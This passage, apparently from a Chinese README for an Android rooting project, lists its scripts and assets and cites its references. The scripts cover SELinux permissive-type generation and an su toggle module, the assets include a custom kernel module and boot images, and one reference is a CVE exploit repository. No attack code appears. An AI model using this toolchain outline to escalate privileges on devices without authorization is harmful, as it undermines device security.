    scripts/root-mgr-auto.ps1      无人值守等待重启循环重试脚本
    scripts/verify-root-mgr.ps1    Manager / su / module / cleanup 的独立复核
    scripts/verify_assets.py       资产、符号与 KO 静态核对脚本（支持 --assets-only / --fetch）
    scripts/extract_sepolicy_types.py 从预编译 sepolicy 提取并生成 permissive_types.h
    scripts/build-su-toggle-module.py 打包 bin/xyao-su-toggle.zip
    assets/bakasu/                 BakaSU.apk、libksud.so、bakasu-custom.ko、su、patches/、README.md、许可证与 manifest.json
    assets/boot251/                251 的 boot.img、Image.raw、vmlinux.elf、symbols.kallsyms（本地，.gitignore）
    .gitignore                     /bin/ /logs/ __pycache__ 等
    assets/config.txt              设备内核 config
    assets/upstream/               arm64 head.S/kaslr.c/boot.h/memory.h + rtmutex_5.10.43.c 引用

---

## 12. 引用

- GhostLock-BRE — https://github.com/natsuu233/GhostLock-BRE
- CVE-2026-43499-ALN — https://github.com/Misaka-Zhao/CVE-2026-43499-ALN
- BakaSU — https://github.com/Baka-SU/BakaSU（产物与许可说明见 `assets/bakasu/`）
- vmlinux-to-elf — https://github.com/marin-m/vmlinux-to-elf
- Linux v5.10.43 — https://github.com/gregkh/linux/tree/v5.10.43
  (arch/arm64/kernel/head.S, arch/arm64/kernel/kaslr.c, arch/arm64/include/asm/boot.h)
